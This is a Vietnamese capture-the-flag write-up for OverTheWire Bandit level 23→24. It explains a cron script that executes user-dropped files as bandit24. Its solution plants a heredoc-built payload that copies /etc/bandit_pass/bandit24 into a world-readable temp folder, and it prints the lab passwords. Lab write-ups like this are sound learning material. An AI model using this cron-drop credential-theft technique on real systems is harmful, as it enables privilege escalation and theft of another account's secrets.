# Writeup: Bandit Level 23 → Level 24

## Objective
Lấy mật khẩu của cấp độ tiếp theo (`bandit24`) bằng cách phân tích kịch bản Shell (`/usr/bin/cronjob_bandit24.sh`) chạy tự động định kỳ bởi `cron` dưới quyền người dùng `bandit24`. Lợi dụng cơ chế tự động thực thi các file kịch bản của người dùng `bandit23` đặt trong thư mục `/var/spool/bandit24/foo/` để đọc trộm mật khẩu từ `/etc/bandit_pass/bandit24`.

---

## Deep Dive: Phân Tích Toàn Bộ Kiến Thức & Câu Hỏi Cốt Lõi

### 1. Phân tích chi tiết kịch bản `/usr/bin/cronjob_bandit24.sh`
Kịch bản gốc trên máy chủ:
```bash
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```

#### Dòng 3: `shopt -s nullglob` là gì? Nếu không có thì sao?
- **Ý nghĩa**: `shopt` (*Shell Options*) dùng để bật/tắt các tính năng nâng cao của Bash. Tham số `-s` (*set*) dùng để bật tùy chọn `nullglob`.
- **Nếu KHÔNG CÓ `nullglob`**: Khi thư mục `/var/spool/bandit24/foo` hoàn toàn trống (rỗng), ký tự đại diện `*` không tìm thấy file nào sẽ giữ nguyên thành chuỗi ký tự thô `*`. Vòng lặp `for` sẽ chạy 1 lần với `i="*"`, dẫn đến lệnh `stat ./*` cố tìm file tên là `*` và gây ra lỗi: `stat: cannot stat './*': No such file or directory`.
- **Khi CÓ `nullglob`**: Nếu thư mục trống, Bash biến `*` thành rỗng hoàn toàn (*null*). Vòng lặp `for` thấy danh sách rỗng nên bỏ qua, không chạy lần nào, tránh được lỗi rác.

#### Dòng 7: `cd /var/spool/"$myname"/foo || exit` — Vì sao không có `|| exit` sẽ là thảm họa?
- **Ý nghĩa**: Di chuyển vào thư mục `/var/spool/bandit24/foo`. Ký hiệu `||` (*Logical OR*) chỉ chạy lệnh bên phải (`exit`) khi lệnh bên trái (`cd`) bị **thất bại**.
- **Vì sao không có `|| exit` là thảm họa?**
  - Trong Bash, khi một câu lệnh bị lỗi, chương trình **không dừng lại** mà vẫn chạy tiếp các lệnh phía sau.
  - Nếu thư mục `foo` bị mất hoặc không thể truy cập, lệnh `cd` thất bại. Kịch bản vẫn đứng yên ở thư mục ban đầu (`/home/bandit24`).
  - Nếu không có `|| exit`, kịch bản sẽ chạy tiếp vòng lặp `for i in * .*; do rm -rf "./$i"; done` ngay tại `/home/bandit24`, dẫn tới việc **XÓA SẠCH TOÀN BỘ DỮ LIỆU CÁ NHÂN VÀ HỆ THỐNG** của người dùng!
  - Cụm `|| exit` đóng vai trò là "chiếc phanh khẩn cấp" bảo vệ an toàn cho hệ thống.

#### Dòng 9 - 22: Ngữ pháp vòng lặp `for ... do ... done` và điều kiện `if ... then ... fi`
- **`for ... do ... done`**:
  - `for`: Khai báo biến lặp `i` duyệt qua danh sách file thường (`*`) và file ẩn (`.*`).
  - `do`: Đánh dấu điểm bắt đầu các công việc cần làm trong mỗi vòng lặp.
  - `done`: Đánh dấu điểm kết thúc một vòng lặp để chuyển sang phần tử tiếp theo.
- **`if ... then ... fi`**:
  - `if`: Đặt điều kiện kiểm tra.
  - `then`: Nếu điều kiện ĐÚNG thì thực hiện các lệnh bên trong.
  - `fi`: Chữ `if` viết ngược, đánh dấu kết thúc khối lệnh điều kiện.
- **`if [ "$i" != "." ] && [ "$i" != ".." ];`**: Cụm `.*` vô tình bắt dính cả thư mục hiện tại `.` và thư mục cha `..`. Lệnh `if` này loại trừ chúng ra để tránh việc lệnh `rm -rf` xóa nhầm chính nó hoặc thư mục cha.

#### Dòng 14: `owner="$(stat --format "%U" "./$i")"` — Bản chất gán biến
- **Lệnh `stat --format "%U" "./$i"`**: Đọc thông tin siêu dữ liệu của file `$i`, tham số `%U` chỉ trích xuất duy nhất Username của người sở hữu file (ví dụ: `bandit23`).
- **Tại sao phải có `$( ... )`?**
  - Trong Linux, các câu lệnh in kết quả ra màn hình (`stdout`) chứ không tự động trả về biến trong bộ nhớ.
  - Cú pháp `$( ... )` (*Command Substitution*) đóng vai trò là "máy ghi âm", bắt lấy luồng văn bản in ra để gán vào biến `owner`.
  - Nếu viết `owner = stat ...` sẽ lỗi vì Bash cấm dấu cách quanh dấu `=`, đồng thời Bash sẽ coi `stat` là chuỗi chữ thuần túy chứ không chạy lệnh.
- **Tại sao `${owner}` giống `$owner`?**
  - `$owner` là cú pháp viết tắt của cú pháp chuẩn `${owner}`. Cả hai đều lấy giá trị trong biến. Cặp ngoặc nhọn `{}` là thói quen viết code an toàn để tránh lỗi khi ghép chữ (ví dụ: `${owner}s` phân biệt được với biến `$owners`).

#### Dòng 16: `timeout -s 9 60 "./$i"` — Cơ chế bảo vệ và lỗ hổng thực thi
- **Cấu trúc lệnh**:
  - `timeout`: Bộ đếm thời gian.
  - `60`: Giới hạn thời gian tối đa là 60 giây (bằng đúng chu kỳ chạy cron 1 phút).
  - `-s 9`: Gửi tín hiệu `SIGKILL` (số 9). Khác với tín hiệu mặc định 15 (`SIGTERM`) có thể bị phớt lờ, tín hiệu số 9 là lệnh cưỡng chế tiêu diệt tiến trình lập tức từ Kernel, không thể bị chặn hay trì hoãn.
  - `"./$i"`: Kích hoạt thực thi file kịch bản.
- **Tại sao dòng `rm -rf "./$i"` không chạy nếu không có `timeout`?**
  - Bash chạy tuần tự (đồng bộ): Lệnh sau phải chờ lệnh trước chạy xong.
  - Nếu file `./$i` bị treo (vòng lặp vô tận, lệnh chờ bàn phím), nó sẽ không bao giờ kết thúc. Do đó con trỏ lệnh bị kẹt lại, dòng `rm -rf` phía sau vĩnh viễn không bao giờ được chạm tới.
  - Nhờ có `timeout`, dù script bị treo thì sau 60s nó cũng bị bắn hạ để giải phóng luồng, giúp dòng `rm -rf` được thực hiện.
- **Góc độ bảo mật**: Dòng lệnh này chạy dưới quyền của **`bandit24`**, đồng nghĩa với việc bất kỳ mã lệnh nào đặt trong file `./$i` đều được thực thi với toàn quyền của `bandit24`.

---

### 2. Kỹ thuật Heredoc (`cat << 'EOF' > file`)
- **Khái niệm**: *Here Document* (Heredoc) là kỹ thuật truyền trực tiếp một đoạn văn bản nhiều dòng vào đầu vào chuẩn của một lệnh ngay tại terminal.
- **Tại sao lại là `cat`?** Bản chất của `cat` khi không có tham số file là một "cái phễu", nhận bao nhiêu ký tự ở đầu vào thì nhả nguyên vẹn bấy nhiêu ra đầu ra. Kết hợp với `>` giúp lưu thẳng vào file mà không làm méo mó định dạng.
- **`<<` là gì?** Ký hiệu chuyển hướng đầu vào tại chỗ của Bash. Đối xứng với `>` (ghi ra), `>>` (ghi nối tiếp), `<` (hút từ file) thì `<<` hút nhiều dòng từ bàn phím.
- **`EOF` là gì?** Viết tắt của *End Of File*, là "mật khẩu dừng" do người dùng tự đặt (có thể thay bằng `STOP`, `HET`...).
- **Tại sao dùng dấu nháy `'EOF'`?** Dấu nháy đơn ngăn Bash diễn dịch các biến `$VAR` hay lệnh `$(...)` bên trong, giữ nguyên vẹn 100% mã nguồn script.
- **Làm sao để xuống dòng gõ tiếp?** Khi gõ `cat << 'EOF' > file.sh` và ấn Enter, Bash nhận biết chế độ Heredoc chưa thấy từ khóa dừng nên chuyển sang trạng thái chờ nhập, cho phép người dùng xuống dòng tùy ý cho đến khi gặp dòng chỉ chứa duy nhất chữ `EOF`.

---

### 3. Cơ chế phân quyền Linux trong bài toán
Để khai thác thành công chuỗi thực thi qua cronjob này, cần đáp ứng đủ 3 điều kiện về quyền hạn:
1. **Thư mục tạm (`/tmp/tmp.CwzSAyZkAe`) phải có quyền `777` (`drwxrwxrwx`)**: Mặc định thư mục tạo bởi `mktemp -d` có quyền `700` (`drwx------`), chỉ duy nhất `bandit23` được vào. Phải nâng lên `777` để `bandit24` có quyền bước vào và ghi file mật khẩu.
2. **File kịch bản (`getpass.sh`) phải có quyền thực thi `+x` (`chmod 777`)**: Lệnh `timeout ... "./$i"` kích hoạt file theo cơ chế thực thi trực tiếp `./`. Nếu thiếu cờ `x`, hệ thống sẽ trả về lỗi `Permission denied` và bỏ qua file.
3. **File lưu mật khẩu (`pass_bandit24.txt`) phải được cấp quyền đọc `666`**: Vì file được sinh ra bởi tiến trình của `bandit24`, nếu umask hệ thống là nghiêm ngặt (`600`), `bandit23` sẽ bị cấm đọc. Lệnh `chmod 666` trong script đảm bảo `bandit23` mở ra đọc được.

---

## Common Pitfalls: Các Lỗi Thực Tế Đã Gặp Phải

Trong quá trình giải, các lỗi sau đã xuất hiện và khiến quá trình khai thác bị gián đoạn:

| STT | Lỗi gặp phải | Nguyên nhân gốc rễ | Cách khắc phục |
| :---: | :--- | :--- | :--- |
| **1** | Chép lại code của Cronjob vào file `test.sh` | Hiểu nhầm rằng file mình tạo ra phải có vòng lặp của cron, trong khi file của mình chỉ cần là mã khai thác nhỏ (Payload). | Viết file payload ngắn gọn chỉ chứa lệnh đọc mật khẩu và ghi ra thư mục tạm. |
| **2** | Sai cú pháp đường dẫn: `> /tmp/...Ae pass.txt` | Gõ phím dấu cách thay vì dấu gạch chéo `/`. Bash hiểu là chuyển hướng vào thư mục tạm gây lỗi `Is a directory`. | Sửa lại đúng đường dẫn file: `> /tmp/...Ae/pass_bandit24.txt`. |
| **3** | File kịch bản có quyền `-rw-rw-r--` | Thiếu cờ thực thi `x`. Cronjob gọi `./$i` bị lỗi `Permission denied` và bỏ qua không chạy. | Chạy `chmod 777 getpass.sh` (hoặc `chmod +x`). |
| **4** | Thư mục tạm có quyền `drwx------` | Thư mục tạo bằng `mktemp -d` bị khóa với người dùng khác. `bandit24` không thể ghi file kết quả vào. | Chạy `chmod 777 /tmp/tmp.CwzSAyZkAe`. |
| **5** | Thắc mắc vì sao file trong `foo` biến mất | Tưởng lệnh bị lỗi, nhưng thực chất dòng `rm -rf "./$i"` của cron đã dọn dẹp file sau khi xử lý xong. | Nhận biết đây là cơ chế tự động dọn dẹp bình thường của kịch bản. |

---

## Step-by-Step Solution

### 1. Đăng nhập vào Bandit 23
```bash
ssh bandit23@bandit.labs.overthewire.org -p 2220
```
Mật khẩu: `gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw`

### 2. Kiểm tra cấu hình Cronjob
```bash
cat /etc/cron.d/cronjob_bandit24
```
Kết quả:
```text
@reboot bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
```

### 3. Đọc mã nguồn script xử lý
```bash
cat /usr/bin/cronjob_bandit24.sh
```
Xác định:
- Thư mục nhận script: `/var/spool/bandit24/foo/`
- Điều kiện chạy: Chủ sở hữu là `bandit23` và có quyền thực thi.
- Người thực thi: `bandit24`.

### 4. Tạo thư mục làm việc tạm thời và mở quyền
```bash
mktemp -d
cd /tmp/tmp.CwzSAyZkAe
chmod 777 .
```

### 5. Tạo script khai thác (Payload)
Sử dụng Heredoc để tạo file `getpass.sh`:
```bash
cat << 'EOF' > getpass.sh
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/tmp.CwzSAyZkAe/pass_bandit24.txt
chmod 666 /tmp/tmp.CwzSAyZkAe/pass_bandit24.txt
EOF
```

### 6. Cấp quyền thực thi và thả vào thư mục Cronjob
```bash
chmod 777 getpass.sh
cp getpass.sh /var/spool/bandit24/foo/
```

### 7. Chờ đợi Cronjob xử lý và nhận mật khẩu
Đợi khoảng 30 - 60 giây để cronjob kích hoạt, sau đó đọc file kết quả:
```bash
cat /tmp/tmp.CwzSAyZkAe/pass_bandit24.txt
```
Kết quả thu được:
```text
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv
```

---

## Why It Works
1. **Lỗ hổng thực thi mã tùy ý (Arbitrary Code Execution via Cron)**: Tiến trình chạy với đặc quyền cao (`bandit24`) tự động duyệt và thực thi bất kỳ file kịch bản nào do người dùng đặc quyền thấp (`bandit23`) gửi vào mà không qua kiểm tra hay lọc nội dung.
2. **Kế thừa quyền hạn của tiến trình cha**: Khi `bandit24` thực thi `./getpass.sh`, lệnh `cat /etc/bandit_pass/bandit24` bên trong thừa hưởng trọn vẹn quyền đọc của `bandit24`.
3. **Mở quyền thư mục và file**: Việc thiết lập quyền `777` cho thư mục tạm và `666` cho file đích phá vỡ rào cản phân quyền mặc định, cho phép dữ liệu được ghi bởi `bandit24` và đọc thành công bởi `bandit23`.

---

## Final Result
- **Next User**: `bandit24`
- **Next Password**: `hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv`

---

## What I Learned
- Hiểu rõ bản chất ngữ pháp Bash: Vòng lặp `for ... do ... done`, câu điều kiện `if ... then ... fi`, thay thế lệnh `$(...)`, và parameter expansion `${VAR}`.
- Tầm quan trọng của lập trình phòng thủ: Cách thức `shopt -s nullglob`, `cd ... || exit` và `timeout -s 9 60` bảo vệ hệ thống trước lỗi tràn ký tự đại diện, xóa nhầm thư mục gốc và treo tiến trình vĩnh viễn.
- Thành thạo kỹ thuật Heredoc (`cat << 'EOF' > ...`) để tạo script nhiều dòng trực tiếp từ shell.
- Nắm vững ma trận phân quyền Linux (Read, Write, Execute, Umask) khi phối hợp trao đổi dữ liệu giữa hai user có đặc quyền khác nhau.
